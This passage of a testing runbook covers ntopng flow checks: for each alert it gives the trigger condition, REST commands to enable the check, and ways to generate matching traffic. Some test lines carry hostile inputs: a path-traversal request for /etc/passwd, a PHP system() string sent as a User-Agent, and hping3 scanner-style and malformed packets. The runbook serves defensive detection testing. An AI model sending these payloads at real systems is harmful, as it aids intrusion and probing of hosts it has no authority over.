  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=modbus_too_many_exceptions' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"operator":"gt","threshold":1}}}'
```

**Generate it:** Against a Modbus/TCP server on port 502 (DPI must classify it as Modbus), request an invalid address so the server answers with exceptions:
```bash
python3 - <<'EOF'
import socket,struct
s=socket.create_connection(("REMOTE",502))
# unit 1, function 3 (read holding registers) at an invalid address
for i in range(3):
    s.send(struct.pack('>HHHBBHH',i,0,6,1,3,65000,10)); s.recv(256)
EOF
```
The server must really reply with exceptions (function 0x83). Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/modbus.pcap` (not verified to contain exceptions). Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "ModbusTCP Too Many Exceptions".

## ModbusTCP Unexpected Function Code (`modbus_unexpected_function_code`)

**Condition:** Packet interface, Enterprise L, Modbus/TCP request whose function code is not in the allowed list (default 3, 6, 16); alerts the first time each code is seen in the flow.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["modbus_unexpected_function_code"]' -d 'enabled=true'
```
Make it fire easily:
```bash
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/set/checks/check_config.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_key=modbus_unexpected_function_code' \
  --data-urlencode 'JSON={"all":{"enabled":true,"script_conf":{"items":[99]}}}'
```

**Generate it:** Allow only code 99 (above) and send any normal Modbus request to a Modbus/TCP server on port 502:
```bash
python3 -c 'import socket,struct;s=socket.create_connection(("REMOTE",502));s.send(struct.pack(">HHHBBHH",1,0,6,1,3,0,2));print(s.recv(256))'
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/modbus.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "ModbusTCP Unexpected Function Code", within seconds.

## Possible AI Inference Traffic (`ndpi_ai_inference_traffic`)

**Condition:** nDPI flow risk NDPI_AI_INFERENCE_TRAFFIC: TLS/HTTP traffic likely used to access a self-hosted LLM (vLLM, llama.cpp). Where nDPI sets it was not found in the local nDPI sources.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_ai_inference_traffic"]' -d 'enabled=true'
```

**Generate it:** Not verified. Try a self-hosted llama.cpp or vLLM server on REMOTE and query it from the monitored host, e.g. `curl -s http://REMOTE:8000/v1/models`. No nDPI test pcap contains this risk (no match in `tests/cfgs/default/result`).

**Check:** Alerts › Explorer › Flow, alert "Possible AI Inference Traffic" within seconds of detection, if your nDPI version sets the risk.

## Anonymous Subscriber (`ndpi_anonymous_subscriber`)

**Condition:** Client IP of the flow is a Tor exit node or iCloud Private Relay address (nDPI lists); only the client is checked, IPv4 needs both addresses public.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_anonymous_subscriber"]' -d 'enabled=true'
```

**Generate it:** Cannot be generated from a normal host: the client IP must be in the Tor exit-node or iCloud Private Relay lists (e.g. a monitored server receiving a connection from a Tor exit node). Use the pcap `/home/biscosi/nDPI/tests/cfgs/default/pcap/flow_risk_lists.pcapng`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Anonymous Subscriber" within seconds.

## Binary Data Transfer (`ndpi_binary_data_transfer`)

**Condition:** HTTP response with content type octet-stream, bz/bz2, x-tar, x-zip or x-bzip, or a Content-Disposition attachment with a non-executable file name (.exe/.msi/.cab give Binary Application Transfer instead).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_binary_data_transfer"]' -d 'enabled=true'
```

**Generate it:** On REMOTE: `head -c 100000 /dev/urandom > data.bin; python3 -m http.server 8099` (it serves .bin as `application/octet-stream`). From the monitored host (plain HTTP, no TLS):
```bash
curl -s http://REMOTE:8099/data.bin -o /dev/null
```
Pcaps with this risk: `/home/biscosi/nDPI/tests/cfgs/default/pcap/KakaoTalk_talk.pcap`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/http.pcapng`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/gnutella.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Binary Data Transfer" within seconds. The risk text may end with "(attempt)" if the response is not 2xx.

## Clear-Text Credentials (`ndpi_clear_text_credentials`)

**Condition:** nDPI finds credentials in a clear-text protocol: FTP USER, Telnet, POP3/IMAP/SMTP, IRC, rsh, HTTP Basic/Digest Authorization header or a form with password/pwd.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_clear_text_credentials"]' -d 'enabled=true'
```

**Generate it:** From the monitored host, plain HTTP with Basic authentication (any HTTP server on port 80; a 401 answer is fine), or FTP:
```bash
curl -s --basic -u demo:demo http://REMOTE/ -o /dev/null
curl -s ftp://demo:demo@REMOTE/ -o /dev/null
```
Pcaps: `/home/biscosi/nDPI/tests/cfgs/default/pcap/http-pwd.pcapng`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/ftp.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Clear-Text Credentials" within seconds.

## Desktop/File Sharing (`ndpi_desktop_or_file_sharing_session`)

**Condition:** nDPI detects RDP, VNC, TeamViewer (UDP), AnyDesk, NoMachine or Radmin.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_desktop_or_file_sharing_session"]' -d 'enabled=true'
```

**Generate it:** From the monitored host open an RDP session to any RDP server, e.g. `xfreerdp /v:REMOTE /cert:ignore /u:demo` (or `vncviewer REMOTE:5900` for VNC). Pcaps: `/home/biscosi/nDPI/tests/cfgs/default/pcap/rdp.pcap`, `/home/biscosi/nDPI/tests/cfgs/default/pcap/anydesk.pcapng`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Desktop or File Sharing Session" within seconds (the alert type may be listed under this longer name in the alert explorer).

## Fragmented DNS Message (`ndpi_dns_fragmented`)

**Condition:** DNS flow with an IPv4 fragment (MF flag or fragmented header) or an IPv6 Fragment extension header.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_dns_fragmented"]' -d 'enabled=true'
```

**Generate it:** Send an oversized DNS query so it is fragmented, with scapy (as root, from the monitored host; the first fragment looks like a DNS query):
```bash
python3 -c 'from scapy.all import *;send(fragment(IP(dst="REMOTE")/UDP(sport=40000,dport=53)/DNS(rd=1,qd=DNSQR(qname="example.com"))/Raw(b"A"*3000),fragsize=1000))'
```
Not verified live. Reliable alternative, pcap: `/home/biscosi/nDPI/tests/cfgs/default/pcap/dns_fragmented.pcap`. Replay with `tcpreplay -i <iface> <pcap>` or read with `ntopng -i <pcap>`.

**Check:** Alerts › Explorer › Flow, alert "Fragmented DNS Message" within seconds.


## Large DNS Packet (512+ bytes) (`ndpi_dns_large_packet`)

**Condition:** UDP DNS packet with payload over 512 bytes and over the EDNS0 size announced in the same packet.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_dns_large_packet"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** A well-behaved server never sends this, so replay the nDPI test capture, or craft one packet with scapy (no EDNS0 option, 600-byte TXT answer):
```bash
tcpreplay -i <iface> /home/biscosi/nDPI/tests/cfgs/default/pcap/dns_fragmented.pcap
# alternative pcap: malformed_dns.pcap
python3 -c "from scapy.all import *; send(IP(dst='<local_dns_client>')/UDP(sport=53,dport=40000)/DNS(qr=1,qd=DNSQR(qname='a.example.com'),an=DNSRR(rrname='a.example.com',type='TXT',rdata='x'*250)/DNSRR(rrname='a.example.com',type='TXT',rdata='y'*250)/DNSRR(rrname='a.example.com',type='TXT',rdata='z'*250)))"
```
The scapy line is untested; the pcap is the safe option (`ntopng -i <pcap>` also works).

**Check:** Alerts > Explorer > Flow, alert "Large DNS Packet (512+ bytes)"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Susp. DNS Traffic (`ndpi_dns_suspicious_traffic`)

**Condition:** DNS message with an obsolete record type (for example MB, type 7), or a queried name whose first label is longer than 48 characters.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_dns_suspicious_traffic"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** From a monitored host:
```bash
dig @8.8.8.8 example.com MB
dig @8.8.8.8 "$(printf 'a%.0s' {1..60}).example.com" A
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/dns-exf.pcap` (also `bad-dns-traffic.pcap`, `dns-tunnel-iodine.pcap`).

**Check:** Alerts > Explorer > Flow, alert "Susp. DNS Traffic"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Error Code (`ndpi_error_code_detected`)

**Condition:** HTTP response with status 400 or higher, or DNS response with a non-zero reply code.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_error_code_detected"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** ```bash
dig @8.8.8.8 does-not-exist-$RANDOM.example.com        # NXDOMAIN
curl -s -o /dev/null http://example.com/does-not-exist   # HTTP 404
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/1kxun.pcap` (also `anyconnect-vpn.pcap`).

**Check:** Alerts > Explorer > Flow, alert "Error Code"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Crawler/Bot (`ndpi_http_crawler_bot`)

**Condition:** HTTP User-Agent containing `+http:`, ` http:`, `Crawler` or `Bot` (any letter case).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_http_crawler_bot"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** ```bash
curl -s -o /dev/null -A "Googlebot/2.1 (+http://www.google.com/bot.html)" http://example.com/
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/bot.pcap`.

**Check:** Alerts > Explorer > Flow, alert "Crawler/Bot"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## HTTP Obsolete Server (`ndpi_http_obsolete_server`)

**Condition:** HTTP response `Server` header `Apache/` below 2.4.0 or `nginx/` below 1.22.0.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_http_obsolete_server"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Run a lab web server on a monitored host that lies about its version, and fetch from another host (or the same one through the monitored interface):
```bash
python3 -c "
import http.server as h
class H(h.SimpleHTTPRequestHandler):
    server_version='Apache/2.2.15'; sys_version=''
h.HTTPServer(('0.0.0.0',8080),H).serve_forever()"
curl -s -o /dev/null http://<server_ip>:8080/
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/exe_download.pcap`.

**Check:** Alerts > Explorer > Flow, alert "HTTP Obsolete Server"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## HTTP Susp. Content (`ndpi_http_suspicious_content`)

**Condition:** First 4 bytes of the HTTP content are not printable (and not gzip, not a BOM).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_http_suspicious_content"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Serve a body that starts with binary bytes:
```bash
printf 'HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 8\r\nConnection: close\r\n\r\n\x4d\x5a\x90\x00ABCD' | nc -l -p 8080
curl -s -o /dev/null http://<server_ip>:8080/
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/trickbot.pcap` (also `http.pcapng`).

**Check:** Alerts > Explorer > Flow, alert "HTTP Susp. Content"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## HTTP Susp. Header (`ndpi_http_suspicious_header`)

**Condition:** `Host` header is an IPv4 address different from the destination IP, or the `Server` header has non-printable characters.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_http_suspicious_header"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** ```bash
curl -s -o /dev/null -H "Host: 1.2.3.4" http://<server_ip>/
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/WebattackXSS.pcap` (also `http_invalid_server.pcap`, `log4j-webapp-exploit.pcap`).

**Check:** Alerts > Explorer > Flow, alert "HTTP Susp. Header"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## HTTP Susp. URL (`ndpi_http_suspicious_url`)

**Condition:** nDPI risk `NDPI_HTTP_SUSPICIOUS_URL` (URL containing `..`); in the nDPI source read here the HTTP dissector does not set it on the flow, so it may not be reproducible.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_http_suspicious_url"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Nothing found that triggers it: no nDPI test pcap prints "HTTP Susp URL". You can still try, but expect no alert:
```bash
curl -s -o /dev/null --path-as-is "http://<server_ip>/a/../../etc/passwd"
```

**Check:** Alerts > Explorer > Flow, alert "HTTP Susp. URL"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## HTTP Susp. User-Agent (`ndpi_http_suspicious_user_agent`)

**Condition:** HTTP User-Agent empty or missing, shorter than 4 or longer than 256 characters, starting with `test`, with `{` `}` `$` or `<?`, or with a `://` that is not http/https.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_http_suspicious_user_agent"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** ```bash
curl -s -o /dev/null -A "" http://example.com/            # missing User-Agent
curl -s -o /dev/null -A '<?php system($_GET[1]); ?>' http://example.com/
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/1kxun.pcap` (also `emotet.pcap`, `http_invalid_server.pcap`).

**Check:** Alerts > Explorer > Flow, alert "HTTP Susp. User-Agent"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Invalid Characters (`ndpi_invalid_characters`)

**Condition:** DNS query name, HTTP Host or TLS/QUIC field with characters not allowed in that field.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_invalid_characters"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Use the pcap (a DNS name with control characters is hard to send with dig):
```bash
tcpreplay -i <iface> /home/biscosi/nDPI/tests/cfgs/default/pcap/dns-invalid-chars.pcap
# alternative: ntopng -i /home/biscosi/nDPI/tests/cfgs/default/pcap/dns-invalid-chars.pcap
```

**Check:** Alerts > Explorer > Flow, alert "Invalid Characters"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Malformed packet (`ndpi_malformed_packet`)

**Condition:** nDPI finds a packet with an invalid format (bad ICMP checksum, invalid DNS header, TCP header too short, invalid IPsec/ISAKMP header...).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_malformed_packet"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** ```bash
sudo hping3 -1 -b -c 3 <target_ip>        # ICMP echo with a bad checksum
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/malformed_dns.pcap` (also `ipsec_isakmp_esp.pcap`, `icmp-tunnel.pcap`).

**Check:** Alerts > Explorer > Flow, alert "Malformed packet"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Malicious Fingerprint (`ndpi_malicious_fingerprint`)

**Condition:** JA4 in the malicious list, SYN with IPv4 options (CVE-2026-98432), SYN with the MPTCP option, SYN with no TCP options (needs nDPI TCP fingerprinting), or unusual 4-byte option SYN.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_malicious_fingerprint"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** ```bash
sudo hping3 -S -w 1024 -p 80 -c 1 <server_ip>     # SYN, window 1024, no TCP options: "massive scanner"
```
It needs nDPI TCP fingerprinting to be on (not verified in ntopng). Pcap alternative with the CVE signatures: `/home/biscosi/nDPI/tests/cfgs/default/pcap/cve_2026_98432_test.pcap` (also `Emotet_infection_url_dga_positive.pcap`).

**Check:** Alerts > Explorer > Flow, alert "Malicious Fingerprint"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Malicious SHA1 TLS Cert. (`ndpi_malicious_sha1_certificate`)

**Condition:** SHA1 of the TLS server certificate is in the malicious SHA1 list loaded in nDPI.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_malicious_sha1_certificate"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** The list must be loaded, so a live test is not practical. Replay the nDPI test capture:
```bash
tcpreplay -i <iface> /home/biscosi/nDPI/tests/cfgs/default/pcap/tls_malicious_sha1.pcapng
```
The alert appears only if the same SHA1 list is loaded in the ntopng nDPI (not verified).

**Check:** Alerts > Explorer > Flow, alert "Malicious SHA1 TLS Cert."; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Malware Host Contacted (`ndpi_malware_host_contacted`)

**Condition:** Server IP is in a custom category of type Malware (blacklist or category list) and the client IP is not.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_malware_host_contacted"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Contact an address that is in a Malware blacklist enabled in ntopng (or add a test address to a custom Malware category list, then):
```bash
curl -s -o /dev/null --max-time 5 http://<malware_listed_ip>/
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/malware.pcap` (needs the same category file loaded, see `custom_categories.pcapng` in the same folder; not verified for ntopng).

**Check:** Alerts > Explorer > Flow, alert "Malware Host Contacted"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Minor Issues (`ndpi_minor_issues`)

**Condition:** DNS answer record with a TTL of 0.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_minor_issues"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Query a name whose record has TTL 0 (for example a record in a lab zone served by dnsmasq or BIND with `0` TTL):
```bash
dig @<lab_dns_ip> ttl0.lab.example A
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/dns-tunnel-iodine.pcap` (also `dns-exf.pcap`, `dnsteal.pcap`).

**Check:** Alerts > Explorer > Flow, alert "Minor Issues"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Mismatching Protocol with IP (`ndpi_mismatching_protocol_with_ip`)

**Condition:** A Microsoft/Amazon/Meta/Google/Apple service is detected, but the server IP is not known to belong to it.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_mismatching_protocol_with_ip"]' -d 'enabled=true'
```
No parameters: nothing else to configure.

**Generate it:** Force a Meta host name to a non-Meta server (the TLS name is Facebook, the IP is not):
```bash
curl -sk -o /dev/null --max-time 5 --resolve www.facebook.com:443:93.184.216.34 https://www.facebook.com/
```
Pcap alternative: `/home/biscosi/nDPI/tests/cfgs/default/pcap/http_ipv6.pcap` (also `quic_t51.pcap`, `4in6tunnel.pcap`).

**Check:** Alerts > Explorer > Flow, alert "Mismatching Protocol with IP"; it appears when the flow protocol is detected, usually within seconds to about a minute (alerts are dequeued periodically).

## Obsolete non-PQC Host (`ndpi_non_pqc`)

**Condition:** flow has risk `NDPI_NON_PQC`; set by ntopng's PQC module on packet interfaces with an Enterprise M license (algorithm not in the open code), or by nProbe on ZMQ.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_non_pqc"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a monitored host open a classic TLS connection: `openssl s_client -connect example.com:443 -servername example.com </dev/null`, or `ssh -o KexAlgorithms=curve25519-sha256 user@host` (non-post-quantum key exchange). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/chrome.pcap` (`tcpreplay -i <iface> <pcap>` or `ntopng -i <pcap>`); whether the PQC module flags it depends on the Enterprise M license.

**Check:** Alerts > Explorer > Flow, alert "Obsolete non-PQC Host"; shown when the flow is detected (seconds).

## Obsolete non-PQC Flow (`ndpi_non_pqc_flow`)

**Condition:** TLS 1.3 ClientHello followed by a ServerHello whose first key-share group is not post-quantum (e.g. x25519).

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_non_pqc_flow"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host: `openssl s_client -connect www.google.com:443 -tls1_3 -groups X25519 </dev/null` (the server must accept the group, and ntopng must see both directions). Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/bets.pcapng` or `chrome.pcap` ("TLS 1.3 negotiated non-PQ group: x25519").

**Check:** Alerts > Explorer > Flow, alert "Obsolete non-PQC Flow"; seconds after the handshake.

## HTTP/TLS/QUIC Numeric Hostname/SNI (`ndpi_numeric_ip_host`)

**Condition:** HTTP `Host` header or TLS/QUIC SNI is a literal IP address.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_numeric_ip_host"]' -d 'enabled=true'
```
No parameters.

**Generate it:** from a local host: `curl -sk -H 'Host: 1.2.3.4' http://<remote_ip>/ -o /dev/null` or simply `curl -s http://93.184.216.34/ -o /dev/null` (Host is the IP); for TLS `openssl s_client -connect 93.184.216.34:443 -servername 93.184.216.34 </dev/null`. Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/1kxun.pcap`.

**Check:** Alerts > Explorer > Flow, alert "HTTP/TLS/QUIC Numeric Hostname/SNI"; seconds.

## Obfuscated Traffic (`ndpi_obfuscated_traffic`)

**Condition:** nDPI `NDPI_OBFUSCATED_TRAFFIC`: TLS-in-TLS, unknown protocol over TLS, ClientHello padding over 500 bytes, obfuscated OpenVPN, chisel WebSocket, or unknown protocol with a fully encrypted first packet.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_obfuscated_traffic"]' -d 'enabled=true'
```
No parameters.

**Generate it:** easiest from a local host to a remote one you control: `nc <remote_ip> 9999 < <(head -c 2000 /dev/urandom)` on an unusual port (unknown protocol, random first packet, "Fully Encrypted"); or a chisel client over WebSocket. Pcap option: `/home/biscosi/nDPI/tests/cfgs/default/pcap/websocket-chisel-ssh.pcap` or `tls_with_huge_ch.pcapng`.

**Check:** Alerts > Explorer > Flow, alert "Obfuscated Traffic"; seconds after the first packets.

## Periodic Flow (`ndpi_periodic_flow`)

**Condition:** the periodicity map (Enterprise L, Behavior Analysis on) marks the flow as repeating at a fixed pace. Disabled by default.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_periodic_flow"]' -d 'enabled=true'
```
No parameters. Behavior Analysis must be enabled in the preferences.

**Generate it:** from a local host, repeat the same request at a fixed interval for several minutes: `while true; do curl -s https://example.com/ -o /dev/null; sleep 10; done` (use the same destination and port each time). No nDPI test pcap (the detection is ntopng-side).

**Check:** Alerts > Explorer > Flow, alert "Periodic Flow" (text like "10 sec"); needs several repetitions, so several minutes.

## Possible Exploit (`ndpi_possible_exploit`)

**Condition:** nDPI `NDPI_POSSIBLE_EXPLOIT`, e.g. Log4J pattern in HTTP, invalid characters in a TLS SNI.

**Enable only this check:**
```bash
# disable every flow check, then enable this one (see "Setup" at the top of the file)
curl -s -u "$NTOP_USER:$NTOP_PASS" -X POST "$NTOP/lua/rest/v2/toggle/checks/batch.lua" \
  --data-urlencode 'check_subdir=flow' --data-urlencode 'script_keys=["ndpi_possible_exploit"]' -d 'enabled=true'
```
No parameters.

